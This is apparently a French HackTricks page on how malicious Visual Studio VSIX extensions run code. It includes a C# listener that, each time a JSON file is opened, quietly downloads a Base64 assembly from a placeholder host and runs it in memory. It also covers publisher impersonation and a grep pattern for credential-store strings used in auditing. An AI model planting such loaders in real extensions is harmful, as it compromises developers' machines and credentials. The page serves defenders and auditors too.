# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Abus des extensions VSIX de Visual Studio

{{#include ../banners/hacktricks-training.md}}

Une extension Visual Studio peut transformer une activité ordinaire dans l’éditeur en exécution de code sous l’identité de l’utilisateur connecté. Une VSIX malveillante, un éditeur se faisant passer pour un autre ou une mise à jour d’extension compromise peuvent atteindre cet utilisateur par les canaux d’installation habituels. Une installation accompagnée d’une invite d’administrateur constitue une procédure d’installation consentie, et non une élévation automatique des privilèges.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Modèle d’exécution

Les extensions VSSDK classiques s’exécutent généralement dans `devenv.exe`. Le modèle plus récent `VisualStudio.Extensibility` exécute principalement les extensions .NET modernes dans un processus distinct : Visual Studio transmet les appels à un processus dédié `Microsoft.ServiceHub.Host.Extensibility`, ce qui préserve la stabilité de l’IDE, mais **n’isole pas** l’extension des autorisations Windows de l’utilisateur. Le nom exact de l’exécutable peut comporter un suffixe indiquant l’architecture, comme `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Déclenchement lors d’une activité ordinaire dans l’éditeur

Plutôt que de proposer uniquement une commande de menu bien visible, une extension peut implémenter `ITextViewOpenClosedListener`. Son callback `TextViewOpenedAsync` est appelé pour les documents correspondants, tandis que `TextViewExtensionConfiguration.AppliesTo` peut limiter l’activation à un type courant comme JSON. Un outil de formatage ou un linter peut continuer à remplir sa fonction annoncée pendant qu’une seconde action s’exécute comme effet secondaire de l’ouverture d’un fichier.<sup>[[1]](#references)[[3]](#references)</sup>

Le modèle simplifié suivant montre les principaux points d’exécution ; il omet l’outil de formatage légitime et la gestion des erreurs pour plus de clarté.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Chargeur d’assembly managé en mémoire déclenché par un événement</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Cette chaîne télécharge du texte en Base64, le décode en octets d’assembly, le charge depuis un `MemoryStream` au moyen d’un `AssemblyLoadContext` déchargeable, invoque par réflexion l’`EntryPoint` sans paramètre ou avec un `string[]`, attend la fin des points d’entrée asynchrones, puis décharge le contexte. La seconde étape n’est pas écrite sur le disque, bien que le VSIX et la DLL principale de l’extension restent des artefacts sur disque. Base64 ne garantit ni l’authenticité ni la confidentialité ; l’utilisation de HTTP permet également à un attaquant situé sur le trajet de remplacer la réponse.<sup>[[1]](#references)</sup>

Parmi les variantes opérationnelles figurent la suppression de toutes les exceptions, afin que la fonctionnalité annoncée continue de fonctionner si la préparation de la charge échoue, ou l’utilisation de `ITextViewChangedListener` pour déclencher l’exécution après des modifications. Le code s’exécute dans l’hôte de l’extension et peut utiliser les API managées, P/Invoke, les fichiers, les identifiants et les processus enfants auxquels cet utilisateur a accès.<sup>[[1]](#references)</sup>

Pour une surface d’exécution propre à un autre éditeur et fondée sur le chargement automatique de plugins natifs, voir :

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Abus de confiance dans le Marketplace et la distribution

Un VSIX peut être reçu sous forme de fichier partagé directement ou transmis par phishing, provenir du Marketplace sur le Web, ou être obtenu par le navigateur Marketplace intégré à Visual Studio. Un processus d’inscription des éditeurs qui impose principalement l’unicité et une liste de mots réservés peut permettre l’utilisation d’identités d’éditeur visuellement évocatrices ; compromettre un éditeur ou une extension déjà considérés comme fiables est encore plus efficace, car cela donne accès à une base d’utilisateurs ayant déjà installé l’extension. L’installation depuis le Marketplace lance Visual Studio Installer et place temporairement le VSIX téléchargé dans `%LOCALAPPDATA%\Temp` ; `payload.vsix` est également utilisé de manière légitime, si bien que le nom de fichier ne constitue pas à lui seul un indicateur.<sup>[[1]](#references)</sup>

MDSec n’a pas identifié de protocole URL Visual Studio permettant d’installer directement une extension. Un opérateur doit néanmoins amener l’utilisateur à installer le VSIX et à lui faire confiance, ou compromettre le canal de distribution d’une extension existante. Un paquet `AllUsers` s’installe dans le dossier d’installation de Visual Studio et peut demander une élévation de privilèges, mais il s’agit du comportement normal d’un programme d’installation auquel l’utilisateur consent, et non d’un moyen automatique d’obtenir les privilèges administrateur ou SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Audit statique à grande échelle

Les paquets VSIX sont généralement des conteneurs ZIP. Un pipeline sûr d’examen du Marketplace peut donc recenser les paquets, les extraire **sans charger le code des extensions**, analyser les manifestes, repérer les surfaces d’exécution et décompiler les assemblies managées avec `ilspycmd`. Examinez en priorité les assemblies propres à l’extension après avoir écarté les dépendances courantes incluses dans le paquet, puis mettez en relation les chaînes associées aux magasins d’identifiants avec des ensembles de comportements tels que lecture de fichiers et envoi sur le réseau, encodage et envoi, téléchargement et exécution, accès au gestionnaire d’identifiants et au réseau, ou capture d’écran et envoi.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Inventoriez également les DLL natives, les cibles MSBuild, les scripts, les modèles T4 et les charges utiles des programmes d’installation, plutôt que de supposer que toutes les surfaces d’exécution reposent sur du code managé. Comparez les comportements suspects à la finalité déclarée dans le manifeste ; la télémétrie et les outils de mise à jour légitimes peuvent ressembler à de l’exfiltration ou à une préparation de charges utiles. Une analyse statique seule ne permet pas de détecter le code empaqueté, obscurci, résolu dynamiquement ou dormant, et n’examiner que la dernière version fait manquer les versions antérieures malveillantes.<sup>[[1]](#references)</sup>

VS Code utilise un hôte d’extensions et un manifeste différents. Pour un partage accessible en écriture servant à l’installation automatisée d’une extension VS Code, consultez [l’exécution via un partage de dépôt d’extensions VS Code](vscode-extension-abuse.md).

Une attaque distincte au chargement d’un projet peut exécuter une [cible MSBuild `GetFrameworkPaths` malveillante](visual-studio-project-msbuild-execution.md) sans installer de VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [MDSec - Les extensions Visual Studio revisitées](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - À propos de VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomie d’un package VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - outil .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - La campagne Blinder Tunnel cible les infrastructures irakiennes](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
